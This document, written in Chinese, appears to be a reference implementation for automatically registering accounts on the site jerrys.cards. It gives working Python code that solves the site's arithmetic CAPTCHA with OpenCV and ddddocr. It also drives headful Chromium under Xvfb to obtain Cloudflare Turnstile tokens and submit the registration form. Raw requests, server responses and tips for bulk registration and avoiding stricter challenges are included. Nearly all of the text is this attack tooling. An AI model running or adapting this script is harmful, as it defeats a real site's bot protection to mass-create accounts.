# jerrys.cards /reg/ 算术图形验证码自动求解 → 自动注册（参考实现）

> 参数与 2026-11-18 实测运行一致（finding_id=33）。本文件是参考实现，按下面顺序组装即可复跑。
> 环境：Linux + Xvfb（Turnstile 需要 headful 浏览器）
> 依赖：pip install playwright opencv-python numpy ddddocr requests && playwright install chromium
>       apt install xvfb

## 0. 常量
BASE = "https://jerrys.cards"
INV  = "<有效邀请码>"          # 实测用的是一位 16 位字符邀请码，样式如 25V8YHRMV8UEZT7W

## 1. 识别算术验证码（离线，纯本地）
# 实测参数：
#   achromatic 判定 : max(R,G,B)-min(R,G,B) < 45  且  像素均值 < 215
#   槽位裁切        : 左 L = x0-30 .. x30 ；中 M = x30 .. x82 ；右 R = x82 .. x126
#   静态元素        : 等号固定在 x127..158, y39..52 ；加号在中间槽位固定位置 —— 两者都不送 OCR
#   识别            : 左右两块分别送 ddddocr 单字模式，答案 = 左 + 右
# 实测样例：L=7,R=9 -> ans=16

```python
import base64, io, re
import cv2, numpy as np, ddddocr

ocr = ddddocr.DdddOcr(show_ad=False)

def solve_arith_captcha(png_bytes: bytes) -> int:
    img = cv2.imdecode(np.frombuffer(png_bytes, np.uint8), cv2.IMREAD_COLOR)
    b, g, r = cv2.split(img)
    mx  = np.max(img, axis=2).astype(int)
    mn  = np.min(img, axis=2).astype(int)
    mean = img.mean(axis=2)
    mask = (((mx - mn) < 45) & (mean < 215)).astype(np.uint8) * 255   # achromatic 笔画
    ys, xs = np.nonzero(mask)
    x0, x1 = int(xs.min()), int(xs.max())          # 笔画整体左右边界
    # 固定槽位（相对 x0/x1 的经验偏移，来自实测图尺寸）
    slots = {
        "L": (max(0, x0 - 30), x0 + 30),
        "R": (x0 + 82, x0 + 126),
    }
    digits = []
    for name, (a, b2) in slots.items():
        crop = mask[:, a:b2]
        ys2, xs2 = np.nonzero(crop)
        if len(xs2) == 0:
            raise RuntimeError(f"slot {name} empty, crop range={a}:{b2}")
        sub = crop[ys2.min():ys2.max()+1, xs2.min():xs2.max()+1]
        sub = cv2.copyMakeBorder(sub, 20, 20, 20, 20, cv2.BORDER_CONSTANT, value=0)
        sub = cv2.resize(sub, (64, 64), interpolation=cv2.INTER_CUBIC)
        txt = ocr.classification(sub).strip()
        digits.append(int(txt[0]))
    return digits[0] + digits[1]
```

> 注意：槽位是相对「首列笔画」的偏移，若目标改版图片尺寸变化先打印 mask 的可视化再重标；
> 不要把 x0+82 之后当字符 —— 等号与加号是静态装饰，会把 ddddocr 带偏。

## 2. 用真实浏览器取页面 + Turnstile token + 提交

```python
import re, random, string, base64, time
from playwright.sync_api import sync_playwright

def rand_user(n=12):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))

def register_once(inv=INV):
    with sync_playwright() as p:
        # headless=False + Xvfb：Turnstile 在无头环境几乎不签发
        br = p.chromium.launch(headless=False)
        ctx = br.new_context()
        pg = ctx.new_page()
        pg.goto(f"{BASE}/reg/?ref={inv}", wait_until="domcontentloaded")

        # 1) 拿验证码 nonce + base64 图（必须与提交同属这一轮 GET）
        nonce = pg.input_value("input[name=captcha_nonce]")
        src = pg.get_attribute("img.captcha-image", "src")           # data:image/png;base64,....
        png = base64.b64decode(src.split(",", 1)[1])
        ans = solve_arith_captcha(png)

        # 2) 等 Turnstile 自动签发
        pg.wait_for_function(
            "() => {const e=document.querySelector('input[name=cf-turnstile-response]');"
            " return e && e.value && e.value.length > 20;}", timeout=60000)
        tok = pg.input_value("input[name=cf-turnstile-response]")
        csrf = pg.input_value("input[name=csrfmiddlewaretoken]")

        user, pwd = rand_user(), "Passw0rd!" + rand_user(6)
        payload = {
            "csrfmiddlewaretoken": csrf,
            "login": user,
            "password": pwd,
            "jabber": "",
            "inv": inv,
            "captcha": str(ans),
            "captcha_nonce": nonce,
            "cf-turnstile-response": tok,
        }
        resp = pg.request.post(f"{BASE}/reg/", form=payload)   # 复用浏览器上下文 cookie
        ok = resp.status == 200 and "/news/" in resp.url
        print("status", resp.status, "url", resp.url, "ans", ans, "->", ok)
        br.close()
        return ok, user, pwd
```

## 3. 原始请求（手工复现形态）

```http
GET /reg/?ref=<邀请码> HTTP/1.1
Host: jerrys.cards
Accept: text/html
```
→ 200，HTML 内含：
- `<img class="captcha-image" src="data:image/png;base64,iVBORw0KG...">`
- `<input type="hidden" name="captcha_nonce" value="<nonce>">`
- `cf-turnstile` 组件（自动签发 `input[name=cf-turnstile-response]`）

```http
POST /reg/ HTTP/1.1
Host: jerrys.cards
Content-Type: application/x-www-form-urlencoded

csrfmiddlewaretoken=<csrf>&login=<随机用户名>&password=<pwd>&jabber=&inv=<邀请码>
&captcha=<A+B>&captcha_nonce=<nonce>&cf-turnstile-response=<token>
```
→ 200，最终 URL 跳 https://jerrys.cards/news/，响应 `Set-Cookie: sessionid=...`

## 4. 判据与失败对照（实测）

| 情形 | 服务端回显 |
|---|---|
| 缺 / 空 Turnstile token | `Security check is not ready` |
| token 有效 + 算术答案错 | `Bad captcha` |
| 同一 token 二次提交 | `Verification failed`（Turnstile 一次性） |
| 全部正确 | 200 → 跳 `/news/`，下发 `sessionid` |

后续验证登录态：
```http
GET /profile/ HTTP/1.1
Host: jerrys.cards
Cookie: sessionid=<新session>
```
→ 200，正文含 `Account · <用户名> · TrustScore 100 | Login: <用户名> | Register date: <时间>`

## 5. 复用要点
- `captcha_nonce` / 图片 / `csrfmiddlewaretoken` / Turnstile token 必须**同一轮页面**取得；跨轮拼接必失败。
- Turnstile 的 token 一次性；失败重试必须重新等 token，不能复用。
- 批量注册时不要频繁换出口 IP（Turnstile 挑战会变严），可先 proxy auto_off。
- 若目标把题目改为乘法/多位数/加干扰线，只需重标槽位坐标，achromatic 分离 + 单字 OCR 流程不变。